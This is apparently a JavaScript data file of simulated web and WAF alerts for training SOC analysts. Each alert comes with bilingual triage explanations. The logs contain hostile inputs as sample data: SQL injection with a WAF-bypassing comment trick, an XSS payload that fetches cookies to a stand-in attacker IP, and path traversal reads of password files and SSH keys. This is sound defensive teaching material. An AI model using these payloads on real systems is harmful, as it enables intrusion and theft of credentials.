// True Positive: web / WAF alerts. eid = OWASP CRS rule id, RATE, or ACCESS (web server access log).
(function () {
  const R = (ru, en) => ({ ru, en });

  window.ALERTS = (window.ALERTS || []).concat([
    {
      id: "web-001", topic: "web", severity: "high", ruleId: "WAF-SQLI-001",
      rule: R("Попытки SQL-инъекции", "SQL injection attempts"),
      query: "source=WAF rule_id IN (942100,942190) | stats count by src_ip, uri",
      hist: { start: "03:03", step: 1, data: [0, 0, 9, 14, 17, 12, 9, 2, 0, 0, 0] },
      events: [
        { t: "03:05:11", eid: 942100, host: "shop.corp.example", user: "", src: "198.51.100.14", info: "GET /catalog?id=12' action=block status=403" },
        { t: "03:05:13", eid: 942190, host: "shop.corp.example", user: "", src: "198.51.100.14", info: "GET /catalog?id=12 UNION SELECT username,password FROM users-- action=block status=403" },
        { more: R("ещё 61 заблокированный запрос с вариациями", "61 more blocked requests with variations") },
        { t: "03:09:40", eid: "ACCESS", host: "shop.corp.example", user: "", src: "198.51.100.14", info: "GET /catalog?id=12/*!50000UNION*//*!50000SELECT*/username,password_hash/**/FROM/**/users-- status=200 size=48211 waf=no_match" }
      ],
      enrich: [
        { title: R("Актив", "Asset"), name: "shop.corp.example", rows: [
          [R("Роль", "Role"), R("интернет-магазин", "online shop")],
          [R("База данных", "Database"), R("клиенты, заказы", "customers, orders")],
          [R("Обычный размер ответа /catalog", "Usual /catalog response size"), R("3-4 КБ", "3-4 KB")]
        ]},
        { title: R("IP-адрес", "IP address"), name: "198.51.100.14", rows: [
          [R("Тип", "Type"), R("внешний", "external")],
          [R("Репутация (TI)", "Reputation (TI)"), R("в списке активных сканеров", "listed as an active scanner")]
        ]}
      ],
      verdict: "attack", actions: ["escalate", "block_ip"],
      mitre: "T1190 Exploit Public-Facing Application",
      explain: {
        ru: "Почти всё WAF заблокировал, но последний запрос прошёл: версионированные комментарии MySQL /*!50000 ... */ обошли сигнатуры. Ключевая деталь в размере ответа: 48 КБ вместо обычных 3-4 КБ при статусе 200. Это значит, что таблица пользователей ушла наружу. Эскалировать как утечку, заблокировать IP, исправить код (параметризованные запросы) и сбросить пароли клиентов.",
        en: "The WAF blocked almost everything, but the last request got through: MySQL versioned comments /*!50000 ... */ bypassed the signatures. The key detail is the response size: 48 KB instead of the usual 3-4 KB with status 200. The users table went out. Escalate as a data breach, block the IP, fix the code (parameterized queries) and reset customer passwords."
      }
    },
    {
      id: "web-002", topic: "web", severity: "medium", ruleId: "WAF-SCAN-003",
      rule: R("Сканирование веб-приложения", "Web application scanning"),
      query: "source=WAF (rule_id=913100 OR status=404) | stats count by src_ip | where count > 300",
      hist: { start: "10:00", step: 10, data: [380, 520, 610, 590, 640, 600, 570, 540, 480, 420, 0, 0] },
      events: [
        { t: "10:02:01", eid: 913100, host: "portal.corp.example", user: "", src: "192.0.2.50", info: "GET /.git/config status=404 UA=\"Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))\"" },
        { t: "10:02:01", eid: 913100, host: "portal.corp.example", user: "", src: "192.0.2.50", info: "GET /wp-admin/ status=404 UA=Nuclei" },
        { t: "10:02:02", eid: 913100, host: "portal.corp.example", user: "", src: "192.0.2.50", info: "GET /admin/.env status=404 UA=Nuclei" },
        { more: R("ещё 5 600 запросов за 2 часа, 98% ответов 404", "5,600 more requests in 2 hours, 98% of responses 404") }
      ],
      enrich: [
        { title: R("IP-адрес", "IP address"), name: "192.0.2.50", rows: [
          [R("Тип", "Type"), R("внешний", "external")],
          [R("Владелец", "Owner"), R("подрядчик по договору П-14", "contractor under contract P-14")]
        ]},
        { title: R("Service Desk", "Service Desk"), name: "CHG-1055", rows: [
          [R("Статус", "Status"), R("одобрена", "approved")],
          [R("Описание", "Description"), R("внешний пентест портала, IP подрядчика 192.0.2.50", "external pentest of the portal, contractor IP 192.0.2.50")],
          [R("Окно работ", "Change window"), "21.12-25.12"]
        ]}
      ],
      verdict: "benign", actions: ["close"],
      mitre: "T1595.002 Vulnerability Scanning",
      explain: {
        ru: "По форме это настоящая атака: Nuclei перебирает типовые уязвимые пути. Но IP и даты совпадают с одобренным пентестом. Это шум. Закрыть и не блокировать, иначе сорвётся пентест. Главное: сверить IP именно с заявкой. Если бы сканировали с другого адреса, это была бы настоящая атака.",
        en: "In form this is a real attack: Nuclei walks through typical vulnerable paths. But the IP and dates match an approved pentest. Benign. Close it and do not block, or you will break the pentest. The key is checking the IP against the ticket. A scan from any other address would be a real attack."
      }
    },
    {
      id: "web-003", topic: "web", severity: "medium", ruleId: "WAF-XSS-002",
      rule: R("Попытки межсайтового скриптинга (XSS)", "Cross-site scripting (XSS) attempts"),
      query: "source=WAF rule_id IN (941100,941110,941160)",
      hist: { start: "22:12", step: 1, data: [0, 0, 14, 18, 8, 0, 0, 0, 0, 0] },
      events: [
        { t: "22:14:10", eid: 941100, host: "portal.corp.example", user: "", src: "203.0.113.9", info: "GET /search?q=<script>alert(document.cookie)</script> action=block status=403" },
        { t: "22:14:12", eid: 941110, host: "portal.corp.example", user: "", src: "203.0.113.9", info: "GET /search?q=<img src=x onerror=fetch('//203.0.113.9/c?'+document.cookie)> action=block status=403" },
        { t: "22:14:15", eid: 941160, host: "portal.corp.example", user: "", src: "203.0.113.9", info: "GET /search?q=%3Csvg%2Fonload%3Dalert(1)%3E action=block status=403" },
        { more: R("ещё 37 запросов, все заблокированы (403)", "37 more requests, all blocked (403)") }
      ],
      enrich: [
        { title: R("IP-адрес", "IP address"), name: "203.0.113.9", rows: [
          [R("Тип", "Type"), R("внешний", "external")],
          [R("Репутация (TI)", "Reputation (TI)"), R("выходной узел Tor", "Tor exit node")],
          [R("Ответов 200 этому IP", "200 responses to this IP"), "0"]
        ]}
      ],
      verdict: "attack", actions: ["block_ip", "close"],
      mitre: "T1190 Exploit Public-Facing Application",
      explain: {
        ru: "Это настоящая атака, а не шум: кто-то пытается украсть cookie через XSS. Но WAF отбил все запросы, успешных ответов ноль. Эскалировать на L2 незачем: заблокировать IP (временно, узлы Tor меняются) и закрыть. Последний запрос закодирован, раскрой его URL-декодером. Отдельно стоит проверить, что /search экранирует вывод.",
        en: "This is a real attack, not noise: someone is trying to steal cookies via XSS. But the WAF blocked every request and there are zero successful responses. No need to bother L2: block the IP (temporarily, Tor exits rotate) and close. The last request is encoded, open it with the URL decoder. Separately, check that /search escapes its output."
      }
    },
    {
      id: "web-004", topic: "web", severity: "high", ruleId: "WAF-SQLI-001",
      rule: R("Попытки SQL-инъекции", "SQL injection attempts"),
      query: "source=WAF rule_id IN (942100,942190) | stats count by src_ip, uri",
      hist: { start: "12:28", step: 1, data: [0, 0, 0, 1, 0, 1, 0, 0, 0, 0] },
      events: [
        { t: "12:31:44", eid: 942100, host: "shop.corp.example", user: "client_5521", src: "198.51.100.200", info: "POST /feedback field=message value=\"Добрый день! Не могу select одну позицию from списка, где доставка or самовывоз = 1\" action=block status=403" },
        { t: "12:33:02", eid: 942100, host: "shop.corp.example", user: "client_5521", src: "198.51.100.200", info: "POST /feedback field=message value=\"Ещё раз: select не работает, когда выбираю from корзины\" action=block status=403" }
      ],
      enrich: [
        { title: R("Клиент", "Customer"), name: "client_5521", rows: [
          [R("Клиент с", "Customer since"), "2023"],
          [R("Заказов", "Orders"), "14"]
        ]},
        { title: R("IP-адрес", "IP address"), name: "198.51.100.200", rows: [
          [R("Тип", "Type"), R("внешний, домашний провайдер", "external, residential ISP")],
          [R("Другие срабатывания WAF", "Other WAF hits"), "0"]
        ]},
        { title: R("Поддержка", "Support"), name: "12:40", rows: [
          [R("Обращение", "Ticket"), R("«Не отправляется отзыв, пишет ошибку 403»", "\"My review will not send, error 403\"")]
        ]}
      ],
      verdict: "fp", actions: ["close"],
      mitre: "",
      explain: {
        ru: "То же правило, что и при настоящей инъекции, но здесь сигнатура поймала слова select, from и or в обычном тексте отзыва. Постоянный клиент дважды пытался отправить сообщение и написал в поддержку. Ложное срабатывание. Закрыть, настроить исключение для поля message на /feedback (а не отключать правило целиком) и ответить клиенту.",
        en: "Same rule as a real injection, but here the signature caught the words select, from and or in a plain review text. A regular customer tried twice and contacted support. False positive. Close it, tune an exclusion for the message field on /feedback (not disable the whole rule) and reply to the customer."
      }
    },
    {
      id: "web-005", topic: "web", severity: "critical", ruleId: "WAF-LFI-004",
      rule: R("Обход каталогов (path traversal)", "Path traversal"),
      query: "source=WAF rule_id IN (930100,930110)",
      hist: { start: "04:10", step: 1, data: [0, 0, 4, 0, 0, 0, 0, 0, 0, 0] },
      events: [
        { t: "04:12:01", eid: 930110, host: "docs.corp.example", user: "", src: "198.51.100.61", info: "GET /download?file=../../../../etc/passwd action=detect status=200 size=2311 content-type=text/plain" },
        { t: "04:12:09", eid: 930110, host: "docs.corp.example", user: "", src: "198.51.100.61", info: "GET /download?file=../../../../etc/shadow action=detect status=500 size=0" },
        { t: "04:12:15", eid: 930110, host: "docs.corp.example", user: "", src: "198.51.100.61", info: "GET /download?file=../../../../home/app/.ssh/id_rsa action=detect status=200 size=2602 content-type=text/plain" },
        { t: "04:12:20", eid: 930110, host: "docs.corp.example", user: "", src: "198.51.100.61", info: "GET /download?file=../../../../opt/app/config/db.yml action=detect status=200 size=412 content-type=text/plain" }
      ],
      enrich: [
        { title: R("Актив", "Asset"), name: "docs.corp.example", rows: [
          [R("Роль", "Role"), R("портал документов, Linux", "document portal, Linux")],
          [R("Режим WAF", "WAF mode"), R("detect (только обнаружение) с 20.12", "detect (monitor only) since 20.12")],
          [R("Обычные ответы /download", "Usual /download responses"), R("PDF, 50 КБ - 5 МБ", "PDF, 50 KB - 5 MB")]
        ]},
        { title: R("IP-адрес", "IP address"), name: "198.51.100.61", rows: [
          [R("Тип", "Type"), R("внешний", "external")],
          [R("Первое появление", "First seen"), "22.12 04:12"]
        ]}
      ],
      verdict: "attack", actions: ["escalate", "block_ip", "isolate"],
      mitre: "T1190 Exploit Public-Facing Application, T1552.004 Private Keys",
      explain: {
        ru: "WAF работает в режиме detect: видит, но не блокирует. Ответы 200 с text/plain вместо PDF значат, что файлы реально отдались: /etc/passwd, приватный SSH-ключ и конфиг с паролем к базе. Это уже компрометация. Эскалировать, заблокировать IP, сменить ключи и пароли, включить блокировку в WAF и исправить код загрузки файлов.",
        en: "The WAF is in detect mode: it sees but does not block. 200 responses with text/plain instead of PDF mean the files were really served: /etc/passwd, a private SSH key and a config with the database password. This is a compromise. Escalate, block the IP, rotate keys and passwords, switch the WAF to blocking and fix the download code."
      }
    },
    {
      id: "web-006", topic: "web", severity: "high", ruleId: "WEB-AUTH-006",
      rule: R("Аномальное число входов в веб-приложение", "Anomalous number of web app logins"),
      query: "source=WebApp uri=\"/api/login\" | stats count, dc(src_ip), dc(login) by status",
      hist: { start: "01:55", step: 5, data: [3, 410, 1880, 2210, 2400, 2350, 2290, 2120, 1150, 6, 4, 2] },
      events: [
        { t: "02:00:12", eid: "ACCESS", host: "shop.corp.example", user: "ivan.p@mail.example", src: "203.0.113.31", info: "POST /api/login status=401" },
        { t: "02:00:12", eid: "ACCESS", host: "shop.corp.example", user: "olga88@mail.example", src: "198.51.100.77", info: "POST /api/login status=401" },
        { t: "02:00:13", eid: "ACCESS", host: "shop.corp.example", user: "test@mail.example", src: "192.0.2.140", info: "POST /api/login status=401" },
        { more: R("ещё 14 800 попыток за 40 мин: 2 300 разных IP, 9 700 разных логинов, 1-2 попытки на логин", "14,800 more attempts in 40 min: 2,300 different IPs, 9,700 different logins, 1-2 attempts per login") },
        { t: "02:21:40", eid: "ACCESS", host: "shop.corp.example", user: "a.kozlova@mail.example", src: "203.0.113.58", info: "POST /api/login status=200" },
        { t: "02:21:41", eid: "ACCESS", host: "shop.corp.example", user: "a.kozlova@mail.example", src: "203.0.113.58", info: "GET /account/payment-methods status=200" }
      ],
      enrich: [
        { title: R("Актив", "Asset"), name: "shop.corp.example", rows: [
          [R("Обычно входов ночью", "Usual logins at night"), R("20-40 в час", "20-40 per hour")],
          [R("Успешных входов в окне", "Successful logins in window"), "37"],
          [R("MFA для клиентов", "Customer MFA"), R("нет", "no")]
        ]},
        { title: R("Источники", "Sources"), name: "2 300 IP", rows: [
          [R("Репутация (TI)", "Reputation (TI)"), R("резидентские прокси", "residential proxies")]
        ]}
      ],
      verdict: "attack", actions: ["escalate", "block_account"],
      mitre: "T1110.004 Credential Stuffing",
      explain: {
        ru: "Тысячи IP и 1-2 попытки на логин означают не перебор, а credential stuffing: прогоняют базу логинов и паролей, утёкших с других сайтов. 37 входов успешны, и сразу смотрят способы оплаты, то есть аккаунты клиентов захвачены. Блокировка IP не поможет, их 2 300. Эскалировать, сбросить пароли и сессии 37 аккаунтов, включить капчу, лимиты и MFA.",
        en: "Thousands of IPs and 1-2 attempts per login mean not brute force but credential stuffing: a database of logins and passwords leaked from other sites is being replayed. 37 logins succeeded and went straight to payment methods, so customer accounts are taken over. Blocking IPs will not help, there are 2,300. Escalate, reset passwords and sessions of the 37 accounts, enable captcha, rate limits and MFA."
      }
    },
    {
      id: "web-007", topic: "web", severity: "medium", ruleId: "WAF-RATE-002",
      rule: R("Превышение лимита запросов", "Rate limit exceeded"),
      query: "source=WAF rule_id=RATE | stats count by src_ip",
      hist: { start: "14:55", step: 5, data: [0, 18000, 31000, 30500, 12500, 0, 0, 0] },
      events: [
        { t: "15:00:03", eid: "RATE", host: "api.corp.example", user: "", src: "10.10.40.15", info: "GET /api/v2/products status=429 UA=\"k6/0.49.0 (https://k6.io/)\"" },
        { t: "15:00:03", eid: "RATE", host: "api.corp.example", user: "", src: "10.10.40.15", info: "POST /api/v2/cart status=429 UA=\"k6/0.49.0 (https://k6.io/)\"" },
        { more: R("ещё 92 000 запросов за 15 мин, все с 10.10.40.15", "92,000 more requests in 15 min, all from 10.10.40.15") }
      ],
      enrich: [
        { title: R("Актив", "Asset"), name: "10.10.40.15", rows: [
          [R("Имя", "Name"), "LOADTEST01"],
          [R("Владелец", "Owner"), R("команда разработки", "development team")]
        ]},
        { title: R("Service Desk", "Service Desk"), name: "CHG-1063", rows: [
          [R("Статус", "Status"), R("одобрена", "approved")],
          [R("Описание", "Description"), R("нагрузочное тестирование API перед релизом с LOADTEST01", "API load test before release from LOADTEST01")],
          [R("Окно работ", "Change window"), "22.12 15:00-15:30"]
        ]}
      ],
      verdict: "benign", actions: ["close"],
      mitre: "",
      explain: {
        ru: "Внутренний хост команды разработки, инструмент нагрузочного тестирования k6, окно одобренной заявки. Лимит сработал правильно, но активность разрешённая. Это шум. Закрыть. Совет на будущее: нагрузочные тесты лучше гонять на тестовом стенде или временно добавлять LOADTEST01 в исключения на время окна.",
        en: "An internal dev team host, the k6 load testing tool, an approved change window. The rate limit worked as designed, but the activity is authorized. Benign. Close it. Advice: run load tests against a staging environment, or temporarily exclude LOADTEST01 for the change window."
      }
    }
  ]);
})();
